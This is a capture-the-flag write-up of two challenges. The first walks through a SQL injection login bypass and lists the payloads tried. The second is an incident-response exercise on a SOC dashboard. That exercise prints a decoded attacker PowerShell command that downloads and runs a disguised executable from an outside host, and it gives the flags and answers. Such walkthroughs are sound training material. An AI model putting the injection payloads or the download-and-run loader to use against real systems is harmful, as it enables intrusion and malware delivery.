# Antechamber / Vestibule
## SQL Injection
*Difficulty: 1 snowflake* | *Vulnerabilities covered: SQL injection*

One of the hints for this challenge provides us with a [list of elf names](files/Antechamber/elf-names.txt). Usually this means we need to find valid usernames from the list. Indeed we can do that by following the "Sign up here" link on the main page of this challenge.

The sign-up page has 3 text fields: Username, Password and Invite Code. Typing text into the Username field sends GET requests to the `/check-username` endpoint, where username availability is checked via the `username` parameter in this format: `/check-username?username=santa`.

We proxied traffic through Burp and sent multiple requests for username checks. The username `angel` is taken!

![Username bruteforcing](files/Antechamber/burp-angel.png)

Back to the main page, which has only two fields: Username and Password. A basic SQL injection payload such as `' OR TRUE--` in the Username field does not work since it appears to filter for alphanumeric characters. We got an "Only alphanumeric characters are allowed" error message whenever any non-alphanumeric character was entered.

Perhaps we can try the Password field, but first it would be good to set the Username field to `angel` so that the username condition of the underlying SQL statement is satisfied. We expect the statement to be of the form `... WHERE <statement1> AND <statement2>`, where `<statement1>` and `<statement2>` are conditions on the username and password. In order for a record to be dumped, we need both conditions satisfied. 

We tried multiple SQL injection payloads in the **Password field** in order to understand the underlying statement a bit better. Here are our attempts and error messages. **In all cases, Username was set to `angel`**.

1. `' OR TRUE--` : Database error: incomplete input
2. `" OR TRUE--` : The username and/or password entered is incorrect.
3. `'` : Database error: unrecognized token: "''')"
4. `"` : The username and/or password entered is incorrect.
5. `foo')--` : The username and/or password entered is incorrect.

The responses here are interesting. From (2) and (4), we gather that double quotes seems to be treated as an actual password character, which could imply that the quoting character used in the statement is the single quote. Now if we had use the single quote to construct the basic SQL injection statement, we get a database error in (1). If we used just ONE single quote and nothing else like in (3), we get an unrecognized token error that has something to do with the right parenthesis character `)`. In (5), we get a password incorrect error, suggesting that the statement is in the correct format

Could a parenthesis character be needed somewhere?

After some trials, we finally found that this payload works: 

```
foo' OR TRUE)--
```

The underlying statement might be of the form `.... AND PASSWORD='<user input>')` with a left parenthesis in the earlier part of the statement, which makes a right parenthesis necessary. We are able to successfully log in and see a partial TODO list.

![TODO list short](files/Antechamber/TODOList.png)

To uncover the additional items in the list, we use the basic injection payload `' OR TRUE--` in the Search tasks text field. The flag **`HHC{y0u_f0und_s0m30n3_3ls3s_t0d0_l1st}`** can be found in one of the TODO list items.

![TODO list complete](files/Antechamber/TODOListComplete.png)

With this challenge completed, Sparkle Redberry offered the translation for **Inscription 6**:

> **When the watch opens, its controller sees the world's hidden secrets.**

## Coldtrail
*Difficulty: 2 snowflakes* | *Topics covered: digital forensics, incident response*

This two-part challenge is based around a SOC dashboard at North Pole. In the first part, as an onboarding exercise for the SOC Analyst, he gets to investigate a false positive incident and answer various questions relating to this incident. Completing this objective unlocks a second one where the analyst has to investigate and establish various key facts of an actual incident.

### Analyst Onboarding

**1 - Onboarding: size up the estate** 
*Open the Device Inventory (Assets > Devices) and report the total number of devices in the NP-SOC estate.*
A: 154 devices (this is shown on the dashboard)

![Total Count](files/Antechamber/ColdTrailTotalNumOfDevices.png)

**2 - Onboarding: locate the domain controller**
*Find the primary domain controller np-dc-01 in the inventory and report its private IP address.*
A: 10.10.2.10 (this can be found on the Device Inventory page)

![np-dc-01](files/Antechamber/ColdTrail_np-dc-01.png)

**3 - Onboarding: walk the device timeline**
*Open np-it-01 and use its Timeline. Find the PsExec (lateral-movement) activity and report its MITRE technique ID.*
A: T1021.002 (the MITRE ID is shown in the Additional Information column in the Timeline view)

![psexec](files/Antechamber/ColdTrail_np-it-01_psexec.png)

**4 - Onboarding: filter the alert queue**
*Open the Alerts queue and filter to Medium severity. One of the two Medium alerts flags a suspicious PowerShell command line: open it and name the .ps1 script that was executed.*
A: `Invoke-WinterPatch.ps1` (this can be found in the Command line field)

![Powershell](files/Antechamber/ColdTrail_powershell.png)

**5 - Onboarding: read the alert evidence**
*Open the "Suspicious PowerShell command line" alert and report the user account that ran the script.*
A: `pminstix` 

![pminstix](files/Antechamber/ColdTrailpminstix.png)

**6 - Onboarding: read the attack story**
*Open the Daily-triage incident and use the incident graph / attack story. Report the low-reputation IP address the workstation connected to.*
A: 104.18.32.77 (see the Incidents page)

![Low reputation IP](files/Antechamber/ColdTrailLowRepIP.png)

**7 - Triage: close out the daily queue**
*You have reviewed every alert in the daily queue and confirmed each is benign, sanctioned activity. Close out your first shift: open the "Daily triage" incident and resolve the whole incident as a False positive. Resolving it closes all of its alerts at once, and completes your onboarding.*

On the Daily triage incident page, click on Manage incident at the top right, set Status to "Resolved" and choose "Other" under the False positive classification, then click Save.

### Investigation - How They Got In

**1 - The way in**
*Every intrusion starts with a single crack. Someone at the North Pole was tricked into letting the attacker in. Whose account was the first foothold?*
A: `wopenslae`

From the Alerts page, open the unresolved "Suspicious Powershell command line" alert. The user ID can be found in the User field.

![First event](files/Antechamber/ColdTrailIncidentFirstEvent.png)

![First event](files/Antechamber/ColdTrailIncidentFirstEventUser.png)

**2 - The quiet passenger**
*Once inside, the attacker left something behind to do the real work, hiding in plain sight. Name the malicious program it staged and ran.*
A: `WebView2Host.exe`

We can find on the same page the name of this malicious program. 

![First event](files/Antechamber/ColdTrailIncidentWebViewExe.png)

**3 - Follow the whispers**
*The hidden program phones home, but its handler's address is buried under layers of encoding. Peel them back and name where it calls.*
A: `frostlink-cdn.planetfrost.icu`

On the same page, we can find the base-64 encoded command that is passed to Powershell for execution. It decodes to this string:

```
$ProgressPreference='SilentlyContinue';$h=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('ZnJvc3RsaW5rLWNkbi5wbGFuZXRmcm9zdC5pY3U='));curl "https://$h/cdn/v2/blob" -OutFile $env:public/blob;sleep 10;move $env:public/blob $env:public/WebView2Host.exe;start $env:public/WebView2Host.exe;$a = "\45.94.31.176\a"                 # I am not a robot - Verification ID: a1b2c3
```

There is yet another base-64 encoded string assigned to the variable `$h`. Decoding it produces the address: `frostlink-cdn.planetfrost.icu` 

![First event](files/Antechamber/ColdTrailEncodedString.png)

### Investigation - Digging Deeper

**4 - Casing the kingdom**
*Inside now, the attacker went looking for a way up. From the foothold they quietly enumerated accounts, users, and group memberships until Defender for Identity flagged the reconnaissance. Which privileged group did they enumerate to find a target worth becoming?*
A: Domain Admins

On the Alerts page, click on the "User and group membership reconnaissance (SAMR)" alert and find "Domain Admins" as one of the groups enumerated.

**5 - Marked for impersonation**
*The attacker studied the domain and quietly chose one identity worth becoming. Which privileged account did they set their sights on?*
A: `adm-evergreen`

Click on the "Security principal reconnaissance (LDAP)" alert. The page describes AD objects getting queried.

**6 - The skeleton key**
*With a stolen identity in hand, the attacker reached for the one secret that unlocks the entire domain. Which account did they replicate?*
A: `krbtgt`

The "Suspected DCSync attack (replication of directory services)" and "Suspected Golden Ticket usage (forged authorization data)" alerts show the `krbtgt` account being targeted.

![First event](files/Antechamber/ColdTrailkrbtgt.png)

**7 - A way back in**
*Careful attackers never rely on a single door. What did this one leave behind to return later?*
A: `svc-telemetry`

The "Suspicious additions to sensitive groups" alert shows the addition of `svc-telemetry` account added to the Domain Admins group.

![First event](files/Antechamber/ColdTrailevergreen.png)

### Investigation - What They Came For

**8 - The sensitive files**
*This was never about the workstations. The attacker came for the North Pole's most guarded work. Where did they take it from?*
A: `np-research-01`

The exfiltration command is shown in the The "Exfiltration of collected data to an external host" alert page.

![Exfiltration](files/Antechamber/ColdTrailExfil.png)

### Investigation - Shutting It Down

**9 - Cut the connection**
*The attacker's channel is still wide open. Shut it: block the external address they are using.*

Go to the Incidents graph for "Domain compromise and research exfiltration via np-wks-pz", click on the node for 185.143.223.47, then Actions>Add Indicator. Choose "Block" under the Response Action list and click "Save".

![Block IP](files/Antechamber/ColdTrailBlockIP.png)

**10 - Contain the first device**
*Cut the attacker off from where it all began: isolate np-wks-pz.*

On the same graph, click on the node for `np-wks-pz`, then Actions>Isolate Device.

![Isolate Devices](files/Antechamber/ColdTrailIsolateDevices.png)

**11 - Stop the leak**
*Data is still walking out the door: isolate np-research-01.*

Similar to the other node, click on `np-research-01` then Actions>Isolate Device.

**12 - Lock them out**
*Close the backdoor you uncovered: disable svc-telemetry.*

Click on `svc-telemetry`, then the 3 dots next to "Mark user as compromised", and select "Disable account".

After all questions have been answered and the incident properly resolved, we obtain the flag **`frostlink-cdn.planetfrost.icu`**. This concludes the challenge.

![Completed 1](files/Antechamber/ColdTrailCompleted1.png)

![Completed 2](files/Antechamber/ColdTrailCompleted2.png)

![Completed 3](files/Antechamber/ColdTrailCompleted3.png)

